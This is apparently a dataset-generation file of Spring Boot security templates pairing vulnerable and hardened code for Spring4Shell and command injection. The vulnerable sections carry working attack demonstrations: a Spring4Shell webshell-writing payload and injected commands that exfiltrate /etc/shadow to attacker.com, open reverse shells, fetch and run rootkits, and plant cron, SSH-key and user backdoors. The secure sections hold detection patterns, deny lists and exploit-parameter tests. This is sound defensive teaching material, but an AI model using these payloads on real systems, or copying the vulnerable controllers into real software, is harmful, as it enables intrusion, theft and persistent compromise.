#!/usr/bin/env python3
"""
Complete Spring Boot Security Code Templates - Part 3
Categories 5-7: RCE/Spring4Shell, Command Injection, Broken Access Control

Author: Scott Thornton, perfecXion.ai
Date: February 5, 2026
Purpose: Complete vulnerable + secure (3-tier) code templates for SecureCode dataset
"""

# =============================================================================
# CATEGORY 5: RCE / Spring4Shell (CVE-2022-22965)
# CVE: CVE-2022-22965 (Spring4Shell)
# OWASP: A06:2021 - Vulnerable Components
# =============================================================================

RCE_SPRING4SHELL_VULNERABLE = '''## Vulnerable Implementation

```java
// VULNERABLE: Spring MVC data binding allows access to ClassLoader properties
// Exploitable via CVE-2022-22965 (Spring4Shell) on JDK 9+
package com.example.api;

import org.springframework.boot.SpringApplication;
import org.springframework.boot.autoconfigure.SpringBootApplication;
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.*;
import java.util.Map;

@SpringBootApplication
public class VulnerableApplication {
    public static void main(String[] args) {
        SpringApplication.run(VulnerableApplication.class, args);
    }
}

@Controller
public class UserController {

    // VULNERABLE: @ModelAttribute allows automatic binding to any property
    // Including "class.classLoader.resources.context.*" properties
    // Attacker can manipulate Tomcat context to write JSP webshell
    @PostMapping("/users")
    public String updateUser(@ModelAttribute User user) {
        // Spring MVC automatically binds request parameters to User object
        // But also allows access to getClass().getClassLoader() chain
        // This enables property manipulation leading to RCE
        return "success";
    }

    @PostMapping("/profile")
    @ResponseBody
    public Map<String, String> updateProfile(@ModelAttribute ProfileUpdate profile) {
        // VULNERABLE: Same issue - any @ModelAttribute is exploitable
        // Attacker can inject properties via nested property paths
        return Map.of("status", "updated", "username", profile.getUsername());
    }
}

// Simple POJO - appears safe but enables property traversal
class User {
    private String name;
    private String email;

    // Standard getters/setters
    // Spring can access: getName(), getEmail()
    // But also: getClass().getClassLoader().getResources()...
    public String getName() { return name; }
    public void setName(String name) { this.name = name; }
    public String getEmail() { return email; }
    public void setEmail(String email) { this.email = email; }
}

class ProfileUpdate {
    private String username;
    private String bio;

    public String getUsername() { return username; }
    public void setUsername(String username) { this.username = username; }
    public String getBio() { return bio; }
    public void setBio(String bio) { this.bio = bio; }
}
```

### Attack Demonstration

**Step 1: Exploit Spring4Shell via malicious POST**
```bash
# Attacker sends specially crafted POST to manipulate ClassLoader
curl -X POST 'http://vulnerable-app.com/users' \
  -d 'class.classLoader.resources.context.parent.pipeline.first.pattern=%{c2}i if("j".equals(request.getParameter("pwd"))){ java.io.InputStream in = %{c1}i.getRuntime().exec(request.getParameter("cmd")).getInputStream(); int a = -1; byte[] b = new byte[2048]; while((a=in.read(b))!=-1){ out.println(new String(b)); } } %{suffix}i' \
  -d 'class.classLoader.resources.context.parent.pipeline.first.suffix=.jsp' \
  -d 'class.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT' \
  -d 'class.classLoader.resources.context.parent.pipeline.first.prefix=shell' \
  -d 'class.classLoader.resources.context.parent.pipeline.first.fileDateFormat='

# Result: Writes shell.jsp to webapps/ROOT directory
```

**Step 2: Access webshell for remote code execution**
```bash
# Webshell is now accessible at:
curl 'http://vulnerable-app.com/shell.jsp?pwd=j&cmd=whoami'
# Output: tomcat

# Attacker has full RCE:
curl 'http://vulnerable-app.com/shell.jsp?pwd=j&cmd=cat%20/etc/passwd'
curl 'http://vulnerable-app.com/shell.jsp?pwd=j&cmd=curl%20attacker.com/exfiltrate%20-d%20@/etc/shadow'
```

**Step 3: Lateral movement and persistence**
```bash
# Download additional payloads
curl 'http://vulnerable-app.com/shell.jsp?pwd=j&cmd=wget%20attacker.com/rootkit.sh'

# Establish reverse shell
curl 'http://vulnerable-app.com/shell.jsp?pwd=j&cmd=bash%20-i%20%3E%26%20/dev/tcp/attacker.com/4444%200%3E%261'

# Install backdoor
curl 'http://vulnerable-app.com/shell.jsp?pwd=j&cmd=echo%20%22*/5%20*%20*%20*%20*%20curl%20attacker.com/beacon%22%20|%20crontab%20-'
```

**Impact:**
- Complete server compromise via remote code execution
- CVE-2022-22965 affected millions of Spring applications
- Publicly exploited within 48 hours of disclosure
- Wormable vulnerability enabling lateral movement
'''

RCE_SPRING4SHELL_SECURE = '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Upgrade Spring Framework and disable dangerous property binding**

```java
// SECURE: Updated Spring version + property binding restrictions
package com.example.api;

import org.springframework.boot.SpringApplication;
import org.springframework.boot.autoconfigure.SpringBootApplication;
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.stereotype.Controller;
import org.springframework.validation.annotation.Validated;
import org.springframework.web.bind.WebDataBinder;
import org.springframework.web.bind.annotation.*;
import org.springframework.web.servlet.config.annotation.WebMvcConfigurer;
import jakarta.validation.Valid;
import jakarta.validation.constraints.*;
import java.util.Map;

@SpringBootApplication
public class SecureApplication {
    public static void main(String[] args) {
        SpringApplication.run(SecureApplication.class, args);
    }
}

// SECURE: Global protection against property traversal
@Configuration
public class SecurityWebConfig implements WebMvcConfigurer {

    @Bean
    public GlobalDataBinderConfiguration globalDataBinderConfiguration() {
        return new GlobalDataBinderConfiguration();
    }
}

@ControllerAdvice
class GlobalDataBinderConfiguration {

    @InitBinder
    public void setAllowedFields(WebDataBinder dataBinder) {
        // SECURE: Block access to class, classLoader, protectionDomain
        // These properties enable ClassLoader manipulation attacks
        String[] denylist = new String[]{
            "class.*",
            "Class.*",
            "*.class.*",
            "*.Class.*"
        };
        dataBinder.setDisallowedFields(denylist);
    }
}

@Controller
public class SecureUserController {

    // SECURE: Use @RequestBody with validated DTOs instead of @ModelAttribute
    // Prevents automatic property binding to arbitrary object properties
    @PostMapping("/users")
    public String updateUser(@Valid @RequestBody UserDTO userDTO) {
        // Only explicitly defined DTO fields can be set
        // No access to getClass().getClassLoader() chain
        // JSON deserialization is safe (no property traversal)
        return "success";
    }

    @PostMapping("/profile")
    @ResponseBody
    public Map<String, String> updateProfile(@Valid @RequestBody ProfileUpdateDTO profile) {
        // SECURE: Validated DTO with explicit fields only
        return Map.of("status", "updated", "username", profile.getUsername());
    }
}

// SECURE: Use immutable DTOs with validation
@Validated
class UserDTO {
    @NotBlank(message = "Name is required")
    @Size(max = 100)
    private String name;

    @Email(message = "Valid email required")
    @NotBlank
    private String email;

    // Only these two fields can be set - no property traversal possible
    public String getName() { return name; }
    public void setName(String name) { this.name = name; }
    public String getEmail() { return email; }
    public void setEmail(String email) { this.email = email; }
}

@Validated
class ProfileUpdateDTO {
    @NotBlank
    @Size(min = 3, max = 50)
    @Pattern(regexp = "^[a-zA-Z0-9_]+$")
    private String username;

    @Size(max = 500)
    private String bio;

    public String getUsername() { return username; }
    public void setUsername(String username) { this.username = username; }
    public String getBio() { return bio; }
    public void setBio(String bio) { this.bio = bio; }
}
```

**Critical: Update pom.xml**
```xml
<!-- SECURE: Spring Framework 5.3.18+ or 6.0.0+ (patched versions) -->
<properties>
    <spring-boot.version>3.0.0</spring-boot.version>
</properties>

<dependencies>
    <!-- Patched Spring Framework version -->
    <dependency>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-web</artifactId>
        <version>3.0.0</version>
    </dependency>
</dependencies>
```

### Tier 2: Essential Defenses (15 min)

**Add runtime protection and request validation**

```java
// SECURE: Runtime validation filter
package com.example.security;

import jakarta.servlet.*;
import jakarta.servlet.http.*;
import org.springframework.stereotype.Component;
import java.io.IOException;
import java.util.regex.Pattern;

@Component
public class PropertyTraversalFilter implements Filter {

    // Patterns indicating Spring4Shell exploitation attempts
    private static final Pattern[] ATTACK_PATTERNS = {
        Pattern.compile("class\\.module\\.classLoader", Pattern.CASE_INSENSITIVE),
        Pattern.compile("class\\.classLoader", Pattern.CASE_INSENSITIVE),
        Pattern.compile("\\.protectionDomain", Pattern.CASE_INSENSITIVE),
        Pattern.compile("\\.resources\\.context", Pattern.CASE_INSENSITIVE),
        Pattern.compile("\\.pipeline\\.first", Pattern.CASE_INSENSITIVE),
        Pattern.compile("Runtime\\.getRuntime", Pattern.CASE_INSENSITIVE),
        Pattern.compile("%\\{.*\\}i", Pattern.CASE_INSENSITIVE) // Log4Shell-style patterns
    };

    @Override
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain)
            throws IOException, ServletException {

        HttpServletRequest httpRequest = (HttpServletRequest) request;
        HttpServletResponse httpResponse = (HttpServletResponse) response;

        // Check all parameter names and values for exploitation patterns
        boolean attackDetected = httpRequest.getParameterMap().entrySet().stream()
            .anyMatch(entry -> {
                String key = entry.getKey();
                String[] values = entry.getValue();

                // Check parameter name
                if (containsAttackPattern(key)) {
                    return true;
                }

                // Check parameter values
                for (String value : values) {
                    if (containsAttackPattern(value)) {
                        return true;
                    }
                }
                return false;
            });

        if (attackDetected) {
            // SECURE: Block request and log security event
            logSecurityEvent(httpRequest, "Spring4Shell exploitation attempt detected");
            httpResponse.setStatus(HttpServletResponse.SC_BAD_REQUEST);
            httpResponse.getWriter().write("Invalid request");
            return;
        }

        chain.doFilter(request, response);
    }

    private boolean containsAttackPattern(String input) {
        if (input == null) return false;

        for (Pattern pattern : ATTACK_PATTERNS) {
            if (pattern.matcher(input).find()) {
                return true;
            }
        }
        return false;
    }

    private void logSecurityEvent(HttpServletRequest request, String message) {
        // Log security event with context
        String clientIp = request.getRemoteAddr();
        String uri = request.getRequestURI();
        String method = request.getMethod();
        String params = request.getQueryString();

        System.err.println(String.format(
            "[SECURITY] %s | IP: %s | Method: %s | URI: %s | Params: %s",
            message, clientIp, method, uri, params
        ));
    }
}
```

**Add Web Application Firewall (WAF) rules**
```yaml
# application.yml - Security configuration
spring:
  mvc:
    throw-exception-if-no-handler-found: true

  security:
    filter:
      dispatcher-types: REQUEST, ERROR

# Custom security settings
security:
  property-binding:
    enabled: false  # Disable dangerous property binding globally

  waf:
    enabled: true
    block-patterns:
      - "class.classLoader"
      - "class.module"
      - ".protectionDomain"
      - ".resources.context"
      - "Runtime.getRuntime"
```

### Tier 3: Production Hardening (30 min)

**Comprehensive RCE detection and response**

```java
// SECURE: Advanced RCE detection system
package com.example.security;

import io.micrometer.core.instrument.Counter;
import io.micrometer.core.instrument.MeterRegistry;
import org.springframework.stereotype.Component;
import org.springframework.web.servlet.HandlerInterceptor;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;
import java.time.Instant;

@Component
public class RCEDetectionInterceptor implements HandlerInterceptor {

    private final MeterRegistry meterRegistry;
    private final Counter rceAttempts;
    private final Map<String, List<Instant>> ipAttackHistory;

    // Track IPs with repeated exploitation attempts
    private static final int MAX_ATTEMPTS = 5;
    private static final long WINDOW_SECONDS = 300; // 5 minutes

    public RCEDetectionInterceptor(MeterRegistry meterRegistry) {
        this.meterRegistry = meterRegistry;
        this.rceAttempts = Counter.builder("security.rce.attempts")
            .description("RCE exploitation attempts detected")
            .tag("type", "spring4shell")
            .register(meterRegistry);
        this.ipAttackHistory = new ConcurrentHashMap<>();
    }

    @Override
    public boolean preHandle(HttpServletRequest request, HttpServletResponse response, Object handler) {
        // Analyze request for RCE indicators
        RCEAnalysis analysis = analyzeRequest(request);

        if (analysis.isSuspicious()) {
            String clientIp = getClientIp(request);

            // Track attack attempts per IP
            recordAttempt(clientIp);

            // Check if IP should be blocked
            if (shouldBlockIp(clientIp)) {
                response.setStatus(HttpServletResponse.SC_FORBIDDEN);
                logCriticalEvent(request, analysis, "IP blocked due to repeated RCE attempts");
                return false;
            }

            // Log and increment metrics
            rceAttempts.increment();
            logSecurityEvent(request, analysis);
        }

        return true;
    }

    private RCEAnalysis analyzeRequest(HttpServletRequest request) {
        RCEAnalysis analysis = new RCEAnalysis();

        // Check for property traversal patterns
        Map<String, String[]> params = request.getParameterMap();
        for (Map.Entry<String, String[]> entry : params.entrySet()) {
            String key = entry.getKey();
            String[] values = entry.getValue();

            // Analyze parameter names
            if (key.contains("class.") || key.contains("Class.")) {
                analysis.addIndicator("Property traversal in parameter name: " + key);
            }

            // Analyze parameter values
            for (String value : values) {
                if (value != null) {
                    checkForRCEPatterns(value, analysis);
                }
            }
        }

        return analysis;
    }

    private void checkForRCEPatterns(String input, RCEAnalysis analysis) {
        // Check for Spring4Shell indicators
        if (input.matches(".*class\\.classLoader.*")) {
            analysis.addIndicator("ClassLoader manipulation detected");
        }
        if (input.contains("pipeline.first")) {
            analysis.addIndicator("Tomcat pipeline manipulation detected");
        }
        if (input.contains("resources.context")) {
            analysis.addIndicator("Context resource manipulation detected");
        }
        if (input.matches(".*Runtime\\.getRuntime.*")) {
            analysis.addIndicator("Runtime.exec() invocation detected");
        }
        if (input.matches(".*%\\{.*\\}.*")) {
            analysis.addIndicator("Expression language injection detected");
        }
    }

    private void recordAttempt(String ip) {
        ipAttackHistory.computeIfAbsent(ip, k -> new ArrayList<>()).add(Instant.now());
    }

    private boolean shouldBlockIp(String ip) {
        List<Instant> attempts = ipAttackHistory.get(ip);
        if (attempts == null || attempts.size() < MAX_ATTEMPTS) {
            return false;
        }

        // Count attempts within time window
        Instant cutoff = Instant.now().minusSeconds(WINDOW_SECONDS);
        long recentAttempts = attempts.stream()
            .filter(timestamp -> timestamp.isAfter(cutoff))
            .count();

        return recentAttempts >= MAX_ATTEMPTS;
    }

    private String getClientIp(HttpServletRequest request) {
        String ip = request.getHeader("X-Forwarded-For");
        if (ip == null || ip.isEmpty()) {
            ip = request.getRemoteAddr();
        }
        return ip;
    }

    private void logSecurityEvent(HttpServletRequest request, RCEAnalysis analysis) {
        System.err.println(String.format(
            "[SECURITY] RCE attempt detected | IP: %s | URI: %s | Indicators: %s",
            getClientIp(request),
            request.getRequestURI(),
            String.join(", ", analysis.getIndicators())
        ));
    }

    private void logCriticalEvent(HttpServletRequest request, RCEAnalysis analysis, String message) {
        System.err.println(String.format(
            "[CRITICAL] %s | IP: %s | URI: %s | Indicators: %s",
            message,
            getClientIp(request),
            request.getRequestURI(),
            String.join(", ", analysis.getIndicators())
        ));
    }

    static class RCEAnalysis {
        private final List<String> indicators = new ArrayList<>();

        void addIndicator(String indicator) {
            indicators.add(indicator);
        }

        boolean isSuspicious() {
            return !indicators.isEmpty();
        }

        List<String> getIndicators() {
            return indicators;
        }
    }
}
```

**Tests**
```java
package com.example.security;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.web.servlet.MockMvc;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.*;

@SpringBootTest
@AutoConfigureMockMvc
class Spring4ShellProtectionTest {

    @Autowired
    private MockMvc mockMvc;

    @Test
    void testSpring4ShellExploitBlocked() throws Exception {
        // Attempt Spring4Shell exploitation
        mockMvc.perform(post("/users")
            .param("class.classLoader.resources.context.parent.pipeline.first.pattern", "malicious")
            .param("class.classLoader.resources.context.parent.pipeline.first.suffix", ".jsp"))
            .andExpect(status().isBadRequest());
    }

    @Test
    void testClassLoaderAccessBlocked() throws Exception {
        mockMvc.perform(post("/users")
            .param("class.module.classLoader.resources", "test"))
            .andExpect(status().isBadRequest());
    }

    @Test
    void testLegitimateRequestAllowed() throws Exception {
        mockMvc.perform(post("/users")
            .contentType("application/json")
            .content("{\"name\":\"John\",\"email\":\"john@example.com\"}"))
            .andExpect(status().isOk());
    }

    @Test
    void testRateLimitingAfterRepeatedAttempts() throws Exception {
        // Simulate 5 attack attempts
        for (int i = 0; i < 5; i++) {
            mockMvc.perform(post("/users")
                .param("class.classLoader.test", "attack"));
        }

        // 6th attempt should be blocked
        mockMvc.perform(post("/users")
            .param("class.classLoader.test", "attack"))
            .andExpect(status().isForbidden());
    }
}
```

**Incident Response Procedures**

```markdown
# Spring4Shell (CVE-2022-22965) Incident Response

## Detection Indicators

**Log Patterns:**
```
[SECURITY] Spring4Shell exploitation attempt detected
Parameter contains: class.classLoader
Parameter contains: pipeline.first.pattern
Parameter contains: resources.context
```

**Network Indicators:**
- POST requests with suspicious parameter names
- Parameters containing "class.classLoader"
- JSP file creation in webapps directory
- Unexpected Java process execution

## Immediate Actions (First 15 Minutes)

1. **Verify if exploitation succeeded:**
```bash
# Check for webshell files
find /opt/tomcat/webapps -name "*.jsp" -mmin -60 -ls

# Check for suspicious Java processes
ps aux | grep -E "(Runtime|ProcessBuilder|exec)"

# Review access logs for Spring4Shell patterns
grep -E "class\.classLoader|pipeline\.first" /var/log/tomcat/access.log
```

2. **Contain the breach:**
```bash
# Block attacker IP at firewall
iptables -A INPUT -s <ATTACKER_IP> -j DROP

# Disable vulnerable endpoint if possible
# Restart application with patched Spring version

# Remove any webshells found
find /opt/tomcat/webapps -name "*.jsp" -mmin -60 -delete
```

3. **Assess damage:**
```bash
# Check for data exfiltration
netstat -an | grep ESTABLISHED

# Review command execution logs
journalctl -u tomcat --since "1 hour ago" | grep -E "(curl|wget|bash)"

# Check for persistence mechanisms
crontab -l
ls -la ~/.ssh/authorized_keys
```

## Investigation (Next 4 Hours)

1. **Analyze attack timeline:**
```bash
# Extract all requests from attacker IP
grep "<ATTACKER_IP>" /var/log/tomcat/access.log > attack_timeline.txt

# Check for successful exploitation
grep -E "(200|201)" attack_timeline.txt | grep -E "class\.classLoader"
```

2. **Determine scope:**
```bash
# List all files modified during attack window
find /opt/tomcat -mmin -120 -ls

# Check for lateral movement
grep "<ATTACKER_IP>" /var/log/auth.log
```

3. **Evidence preservation:**
```bash
# Capture memory dump
gcore $(pgrep -f tomcat)

# Preserve logs
tar -czf incident_logs_$(date +%Y%m%d_%H%M%S).tar.gz \
  /var/log/tomcat/*.log \
  /var/log/nginx/*.log
```

## Remediation

1. **Patch immediately:**
```xml
<!-- Update to Spring Boot 3.0.0+ or Spring Framework 5.3.18+ -->
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-web</artifactId>
    <version>3.0.0</version>
</dependency>
```

2. **Deploy workarounds:**
- Implement property binding restrictions (Tier 1 fixes)
- Deploy WAF rules blocking exploitation patterns
- Enable RCE detection interceptor

3. **Verify remediation:**
```bash
# Test with Spring4Shell PoC
python3 spring4shell_poc.py http://localhost:8080/users

# Should return 400 Bad Request or 403 Forbidden
```

## Post-Incident Hardening

1. Implement all Tier 3 defenses
2. Deploy runtime application self-protection (RASP)
3. Enable comprehensive logging and monitoring
4. Conduct security audit of all @ModelAttribute uses
5. Implement automated vulnerability scanning in CI/CD
```
'''

# =============================================================================
# CATEGORY 6: Command Injection
# CVE: CWE-78 (OS Command Injection)
# OWASP: A03:2021 - Injection
# =============================================================================

COMMAND_INJECTION_VULNERABLE = '''## Vulnerable Implementation

```java
// VULNERABLE: User input directly passed to Runtime.exec()
package com.example.tools;

import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import java.io.*;
import java.util.*;

@RestController
@RequestMapping("/api/tools")
public class SystemToolsController {

    // VULNERABLE: Command injection via filename parameter
    @GetMapping("/ping")
    public ResponseEntity<String> pingHost(@RequestParam String host) {
        try {
            // DANGEROUS: User input concatenated into shell command
            // Attacker can inject additional commands via shell metacharacters
            String command = "ping -c 4 " + host;

            Process process = Runtime.getRuntime().exec(command);
            BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream())
            );

            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }

            return ResponseEntity.ok(output.toString());

        } catch (IOException e) {
            return ResponseEntity.internalServerError()
                .body("Error: " + e.getMessage());
        }
    }

    // VULNERABLE: Image processing with user-controlled filename
    @PostMapping("/convert")
    public ResponseEntity<String> convertImage(
        @RequestParam String inputFile,
        @RequestParam String format
    ) {
        try {
            // VULNERABLE: Shell command with user input
            String command = String.format(
                "convert %s output.%s",
                inputFile,
                format
            );

            Runtime.getRuntime().exec(command);
            return ResponseEntity.ok("Conversion started");

        } catch (IOException e) {
            return ResponseEntity.internalServerError()
                .body("Error: " + e.getMessage());
        }
    }

    // VULNERABLE: Backup utility with path injection
    @PostMapping("/backup")
    public ResponseEntity<String> createBackup(@RequestParam String directory) {
        try {
            // VULNERABLE: User controls directory path in tar command
            String command = "tar -czf backup.tar.gz " + directory;

            Process process = Runtime.getRuntime().exec(command);
            process.waitFor();

            return ResponseEntity.ok("Backup created successfully");

        } catch (IOException | InterruptedException e) {
            return ResponseEntity.internalServerError()
                .body("Error: " + e.getMessage());
        }
    }
}
```

### Attack Demonstration

**Step 1: Basic command injection via semicolon**
```bash
# Inject additional command after ping
curl 'http://vulnerable-app.com/api/tools/ping?host=8.8.8.8;whoami'

# Output includes:
# PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
# ... ping results ...
# root  <-- Output of injected whoami command
```

**Step 2: Reverse shell via command injection**
```bash
# Inject bash reverse shell
curl 'http://vulnerable-app.com/api/tools/ping?host=8.8.8.8;bash+-c+"bash+-i+>%26+/dev/tcp/attacker.com/4444+0>%261"'

# Attacker receives shell connection on port 4444:
# nc -lvnp 4444
# Connection from victim-app.com:53891
# bash: no job control in this shell
# root@victim-app:/opt/app#
```

**Step 3: Data exfiltration**
```bash
# Exfiltrate sensitive files
curl 'http://vulnerable-app.com/api/tools/ping?host=8.8.8.8;curl+attacker.com+-d+@/etc/passwd'

# Download and execute malware
curl 'http://vulnerable-app.com/api/tools/convert?inputFile=test.jpg;wget+attacker.com/rootkit.sh+-O+/tmp/r.sh;bash+/tmp/r.sh&format=png'

# Create backdoor user
curl 'http://vulnerable-app.com/api/tools/backup?directory=/data;useradd+-m+-p+$(openssl+passwd+-1+password123)+backdoor'
```

**Step 4: Lateral movement and persistence**
```bash
# Add SSH key for persistent access
curl 'http://vulnerable-app.com/api/tools/ping?host=8.8.8.8;mkdir+-p+~/.ssh;echo+"ssh-rsa+AAAA...+attacker"+>>+~/.ssh/authorized_keys'

# Install cron job for persistence
curl 'http://vulnerable-app.com/api/tools/ping?host=8.8.8.8;echo+"*/5+*+*+*+*+curl+attacker.com/beacon"+|+crontab+-'

# Disable firewall and security tools
curl 'http://vulnerable-app.com/api/tools/ping?host=8.8.8.8;systemctl+stop+firewalld;systemctl+disable+firewalld'
```

**Impact:**
- Complete server compromise with root-level access
- Data exfiltration of sensitive files
- Installation of persistent backdoors
- Lateral movement to other systems
- Cryptomining, ransomware deployment
'''

COMMAND_INJECTION_SECURE = '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Use ProcessBuilder with argument arrays - never concatenate user input into shell commands**

```java
// SECURE: ProcessBuilder with separate arguments prevents injection
package com.example.tools;

import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import jakarta.validation.constraints.*;
import java.io.*;
import java.util.*;

@RestController
@RequestMapping("/api/tools")
public class SecureSystemToolsController {

    // SECURE: ProcessBuilder with argument array prevents command injection
    @GetMapping("/ping")
    public ResponseEntity<String> pingHost(
        @RequestParam @Pattern(regexp = "^[a-zA-Z0-9.-]+$") String host
    ) {
        try {
            // SECURE: Each argument is passed separately, no shell interpretation
            ProcessBuilder pb = new ProcessBuilder("ping", "-c", "4", host);
            pb.redirectErrorStream(true);

            Process process = pb.start();
            BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream())
            );

            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }

            int exitCode = process.waitFor();
            if (exitCode != 0) {
                return ResponseEntity.badRequest().body("Ping failed");
            }

            return ResponseEntity.ok(output.toString());

        } catch (IOException | InterruptedException e) {
            return ResponseEntity.internalServerError()
                .body("Error executing command");
        }
    }

    // SECURE: Strict input validation + ProcessBuilder
    @PostMapping("/convert")
    public ResponseEntity<String> convertImage(
        @RequestParam @Pattern(regexp = "^[a-zA-Z0-9_-]+\\.(jpg|png|gif)$") String inputFile,
        @RequestParam @Pattern(regexp = "^(jpg|png|gif)$") String format
    ) {
        try {
            // SECURE: Validate file exists and is in allowed directory
            File input = new File("/uploads/" + inputFile);
            if (!input.exists() || !input.isFile()) {
                return ResponseEntity.badRequest().body("Invalid input file");
            }

            String outputFile = "output." + format;

            // SECURE: ProcessBuilder with explicit arguments
            ProcessBuilder pb = new ProcessBuilder(
                "convert",
                input.getAbsolutePath(),
                "/outputs/" + outputFile
            );

            Process process = pb.start();
            int exitCode = process.waitFor();

            if (exitCode == 0) {
                return ResponseEntity.ok("Conversion completed: " + outputFile);
            } else {
                return ResponseEntity.internalServerError()
                    .body("Conversion failed");
            }

        } catch (IOException | InterruptedException e) {
            return ResponseEntity.internalServerError()
                .body("Error during conversion");
        }
    }

    // SECURE: Path validation + allowlist + ProcessBuilder
    @PostMapping("/backup")
    public ResponseEntity<String> createBackup(
        @RequestParam @Pattern(regexp = "^[a-zA-Z0-9_/-]+$") String directory
    ) {
        try {
            // SECURE: Validate directory is within allowed paths
            File targetDir = new File(directory).getCanonicalFile();
            File allowedBase = new File("/data").getCanonicalFile();

            if (!targetDir.getAbsolutePath().startsWith(allowedBase.getAbsolutePath())) {
                return ResponseEntity.badRequest()
                    .body("Directory not in allowed paths");
            }

            if (!targetDir.exists() || !targetDir.isDirectory()) {
                return ResponseEntity.badRequest()
                    .body("Invalid directory");
            }

            String backupFile = "/backups/backup-" + System.currentTimeMillis() + ".tar.gz";

            // SECURE: ProcessBuilder with explicit arguments
            ProcessBuilder pb = new ProcessBuilder(
                "tar",
                "-czf",
                backupFile,
                "-C",
                targetDir.getParent(),
                targetDir.getName()
            );

            Process process = pb.start();
            int exitCode = process.waitFor();

            if (exitCode == 0) {
                return ResponseEntity.ok("Backup created: " + backupFile);
            } else {
                return ResponseEntity.internalServerError()
                    .body("Backup failed");
            }

        } catch (IOException | InterruptedException e) {
            return ResponseEntity.internalServerError()
                .body("Error creating backup");
        }
    }
}
```

### Tier 2: Essential Defenses (15 min)

**Add command allowlisting and comprehensive validation**

```java
// SECURE: Command execution framework with allowlisting
package com.example.security;

import org.springframework.stereotype.Service;
import java.io.*;
import java.nio.file.*;
import java.util.*;
import java.util.concurrent.TimeUnit;

@Service
public class SecureCommandExecutor {

    // Allowlist of permitted commands
    private static final Set<String> ALLOWED_COMMANDS = Set.of(
        "ping",
        "tar",
        "convert",
        "identify",
        "zip"
    );

    // Maximum execution time to prevent resource exhaustion
    private static final long COMMAND_TIMEOUT_SECONDS = 30;

    // Base directories for path validation
    private static final Map<String, Path> ALLOWED_PATHS = Map.of(
        "uploads", Paths.get("/uploads").toAbsolutePath(),
        "outputs", Paths.get("/outputs").toAbsolutePath(),
        "data", Paths.get("/data").toAbsolutePath(),
        "backups", Paths.get("/backups").toAbsolutePath()
    );

    public CommandResult execute(CommandRequest request) throws CommandExecutionException {
        // Validate command is in allowlist
        if (!ALLOWED_COMMANDS.contains(request.getCommand())) {
            throw new CommandExecutionException(
                "Command not allowed: " + request.getCommand()
            );
        }

        // Validate all arguments
        validateArguments(request.getArguments());

        // Build process
        ProcessBuilder pb = new ProcessBuilder();
        pb.command(buildCommandArray(request));
        pb.redirectErrorStream(true);

        try {
            Process process = pb.start();

            // Enforce timeout to prevent resource exhaustion
            boolean completed = process.waitFor(COMMAND_TIMEOUT_SECONDS, TimeUnit.SECONDS);

            if (!completed) {
                process.destroyForcibly();
                throw new CommandExecutionException("Command timeout exceeded");
            }

            // Capture output
            String output = readProcessOutput(process.getInputStream());
            int exitCode = process.exitValue();

            return new CommandResult(exitCode, output);

        } catch (IOException | InterruptedException e) {
            throw new CommandExecutionException("Command execution failed", e);
        }
    }

    private List<String> buildCommandArray(CommandRequest request) {
        List<String> command = new ArrayList<>();
        command.add(request.getCommand());
        command.addAll(request.getArguments());
        return command;
    }

    private void validateArguments(List<String> arguments) throws CommandExecutionException {
        for (String arg : arguments) {
            // Check for shell metacharacters
            if (containsShellMetacharacters(arg)) {
                throw new CommandExecutionException(
                    "Argument contains invalid characters: " + arg
                );
            }

            // Validate file paths if argument looks like a path
            if (arg.startsWith("/") || arg.contains("..")) {
                validatePath(arg);
            }
        }
    }

    private boolean containsShellMetacharacters(String input) {
        // Detect shell metacharacters that enable command injection
        String[] dangerous = {
            ";", "&", "|", "`", "$", "(", ")", "<", ">",
            "\n", "\r", "\\", "'", "\"", "*", "?", "[", "]"
        };

        for (String meta : dangerous) {
            if (input.contains(meta)) {
                return true;
            }
        }
        return false;
    }

    private void validatePath(String pathString) throws CommandExecutionException {
        try {
            Path path = Paths.get(pathString).toAbsolutePath().normalize();

            // Check if path is within any allowed base directory
            boolean pathAllowed = ALLOWED_PATHS.values().stream()
                .anyMatch(basePath -> path.startsWith(basePath));

            if (!pathAllowed) {
                throw new CommandExecutionException(
                    "Path not in allowed directories: " + pathString
                );
            }

        } catch (InvalidPathException e) {
            throw new CommandExecutionException("Invalid path: " + pathString, e);
        }
    }

    private String readProcessOutput(InputStream inputStream) throws IOException {
        BufferedReader reader = new BufferedReader(new InputStreamReader(inputStream));
        StringBuilder output = new StringBuilder();
        String line;

        while ((line = reader.readLine()) != null) {
            output.append(line).append("\n");
        }

        return output.toString();
    }

    // Data classes
    public static class CommandRequest {
        private final String command;
        private final List<String> arguments;

        public CommandRequest(String command, List<String> arguments) {
            this.command = command;
            this.arguments = arguments;
        }

        public String getCommand() { return command; }
        public List<String> getArguments() { return arguments; }
    }

    public static class CommandResult {
        private final int exitCode;
        private final String output;

        public CommandResult(int exitCode, String output) {
            this.exitCode = exitCode;
            this.output = output;
        }

        public int getExitCode() { return exitCode; }
        public String getOutput() { return output; }
        public boolean isSuccess() { return exitCode == 0; }
    }

    public static class CommandExecutionException extends Exception {
        public CommandExecutionException(String message) {
            super(message);
        }

        public CommandExecutionException(String message, Throwable cause) {
            super(message, cause);
        }
    }
}
